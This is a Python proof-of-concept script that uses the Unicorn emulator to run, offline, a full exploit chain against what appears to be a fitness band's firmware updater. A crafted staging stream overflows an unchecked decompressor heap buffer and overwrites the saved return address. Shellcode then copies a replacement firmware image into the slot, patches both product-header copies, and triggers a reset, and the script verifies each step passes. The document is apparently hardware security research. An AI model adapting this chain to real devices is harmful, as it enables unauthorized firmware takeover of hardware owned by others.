#!/usr/bin/env python3
"""End-to-end offline run of the corrected chain.

Flow (all inside Unicorn, band untouched):

  * `D3` has written the staging stream to the inactive slot;
  * `D6` calls `0x54d40`; its first block is the overflow block, so the
    decompressor reads it from the slot into the 0x1400-byte heap buffer
    without a length check.  The saved `lr` is overwritten with the entry
    address carried by the spray.
  * control returns to `stage.bin` in the slot; it copies the raw `Qq` image
    from slot offset `FW_SRC` down to offset 0, then patches `Pp`, then
    requests a reset.

The decompressor's *write* device is NVMS partition 8 (the resource
partition), modelled separately: the corrected staging layout never reaches
a store block, so partition 8 must receive zero writes.

Success: the raw firmware is at slot offset 0, `Pp` names the slot in both
copies with a valid CRC, the resource partition is untouched, and a reset is
requested.

Usage:
    python3 poc_full.py stage82-b.bin /path/zephyr.fw [payload.bin] [a|b]
"""

from __future__ import annotations

import struct
import sys

from unicorn import UC_HOOK_CODE, UC_HOOK_MEM_WRITE
from unicorn.arm_const import (
    UC_ARM_REG_LR,
    UC_ARM_REG_PC,
    UC_ARM_REG_R0,
    UC_ARM_REG_R1,
    UC_ARM_REG_R2,
    UC_ARM_REG_R3,
    UC_ARM_REG_SP,
)

sys.path.insert(0, "../2026-11-29-offline-emulation")
sys.path.insert(0, "../../tools/src")
from probe import Machine, SRAM_TOP  # noqa: E402
from miband6lab.da1469x import build_product_header  # noqa: E402
from poc_commit import FLASH_SIZE, RESET_REG, MockNvms  # noqa: E402

SLOT_FLASH_B = 0x400000
SLOT_XIP_B = 0x1640_0000
SLOT_FLASH_A = 0x2000
SLOT_XIP_A = 0x1600_2000
RES_SIZE = 0x400000            # partition 8, modelled only


def main(argv: list[str]) -> int:
    stage_path = argv[1] if len(argv) > 1 else "stage82-b.bin"
    fw_path = argv[2] if len(argv) > 2 else ""
    payload_path = argv[3] if len(argv) > 3 else "/tmp/opencode/payload.bin"
    target = (argv[4] if len(argv) > 4 else "b").lower()
    if target == "b":
        SLOT_FLASH, SLOT_XIP = SLOT_FLASH_B, SLOT_XIP_B
        active, update = 0x2000, 0x400000
    elif target == "a":
        SLOT_FLASH, SLOT_XIP = SLOT_FLASH_A, SLOT_XIP_A
        active, update = 0x400000, 0x2000
    else:
        raise SystemExit("slot must be 'a' or 'b'")
    staging = open(stage_path, "rb").read()
    payload = open(payload_path, "rb").read()

    flash = bytearray(b"\xff" * FLASH_SIZE)
    pp = build_product_header(active, flash="W25Q256JW")
    flash[0:0x1000] = pp
    flash[0x1000:0x2000] = pp
    flash[SLOT_FLASH:SLOT_FLASH + len(staging)] = staging  # D3 already ran
    res = bytearray(b"\xff" * RES_SIZE)

    m = Machine(payload)
    uc = m.uc
    uc.mem_map(SLOT_XIP, 0x40_0000)          # cached window for execution
    uc.mem_write(SLOT_XIP, staging)
    uc.mem_map(RESET_REG & ~0xFFF, 0x1000)
    mock = MockNvms(flash)
    mock.install(uc)

    reads: list[tuple[int, int]] = []
    res_writes: list[tuple[int, int]] = []

    def hook(uc, address, _size, _user):
        if address in (0xDE098, 0xDF258, 0xDDF50, 0x30BD4, 0x30C5C):
            uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR))
        elif address == 0xE7ABC:
            dev = uc.reg_read(UC_ARM_REG_R0)
            off = uc.reg_read(UC_ARM_REG_R1)
            buf = uc.reg_read(UC_ARM_REG_R2)
            length = uc.reg_read(UC_ARM_REG_R3)
            if dev == 0x1111:                # decompressor's read device: slot
                data = bytes(flash[SLOT_FLASH + off:SLOT_FLASH + off + length])
                uc.mem_write(buf, data + bytes(length - len(data)))
                reads.append((off, length))
                rc = length
            else:                            # shellcode / NVMS
                rc = mock.read(dev, off, buf, length, uc)
            uc.reg_write(UC_ARM_REG_R0, rc)
            uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR))
        elif address == 0xE7B02:
            mock.pointer(uc.reg_read(UC_ARM_REG_R0),
                         uc.reg_read(UC_ARM_REG_R1),
                         uc.reg_read(UC_ARM_REG_R3), uc)
            uc.reg_write(UC_ARM_REG_R0, uc.reg_read(UC_ARM_REG_R2))
            uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR))
        elif address == 0x52628:
            dev = uc.reg_read(UC_ARM_REG_R0)
            off = uc.reg_read(UC_ARM_REG_R1)
            buf = uc.reg_read(UC_ARM_REG_R2)
            length = uc.reg_read(UC_ARM_REG_R3)
            data = bytes(uc.mem_read(buf, length))
            if dev == 0x2222:                # decompressor's write device: res
                end = min(off + length, RES_SIZE)
                res[off:end] = data[:end - off]
                res_writes.append((off, length))
                rc = 1
            else:
                rc = 1 if mock.write(dev, off, buf, length, uc) else 0
            uc.reg_write(UC_ARM_REG_R0, rc)
            uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR))

    def on_write(uc, access, address, size, value, _user):
        if address == RESET_REG:
            mock.reset = True
            uc.emu_stop()

    uc.hook_add(UC_HOOK_CODE, hook)
    uc.hook_add(UC_HOOK_MEM_WRITE, on_write)

    sp = SRAM_TOP - 0x20
    uc.reg_write(UC_ARM_REG_SP, sp)
    for off in (0, 4, 0x58, 0x5C):
        uc.mem_write(sp + off, bytes(4))
    uc.reg_write(UC_ARM_REG_R0, 0x1111)
    uc.reg_write(UC_ARM_REG_R1, 0)
    uc.reg_write(UC_ARM_REG_R2, len(staging))
    uc.reg_write(UC_ARM_REG_R3, 0x2222)
    uc.reg_write(UC_ARM_REG_LR, 0x0FF0_0001)

    error = None
    try:
        uc.emu_start(0x54D40 | 1, 0, count=80_000_000)
    except Exception as exc:  # noqa: BLE001
        error = exc

    want_pp = build_product_header(active, update, flash="W25Q256JW")
    pp0 = bytes(flash[0:0x1000])
    pp1 = bytes(flash[0x1000:0x2000])
    fw_ok = True
    if fw_path:
        fw = open(fw_path, "rb").read()
        fw_ok = bytes(flash[SLOT_FLASH:SLOT_FLASH + len(fw)]) == fw

    res_untouched = not res_writes and res == b"\xff" * RES_SIZE
    print(f"staging {len(staging)} bytes; slot reads {len(reads)}, "
          f"res writes {len(res_writes)}")
    print(f"firmware at slot 0: {fw_ok}")
    print(f"Pp+6 = 0x{struct.unpack_from('<I', flash, 6)[0]:x}")
    print(f"Pp copies match: {pp0 == want_pp} {pp1 == want_pp}")
    print(f"resource partition untouched: {res_untouched}")
    print(f"reset requested: {mock.reset}")
    print(f"pc=0x{uc.reg_read(UC_ARM_REG_PC):08x}"
          + (f" ({error})" if error else ""))

    ok = fw_ok and pp0 == want_pp and pp1 == want_pp and res_untouched \
        and mock.reset
    print("full chain:", "PASS" if ok else "FAIL")
    return 0 if ok else 1


if __name__ == "__main__":
    raise SystemExit(main(sys.argv))
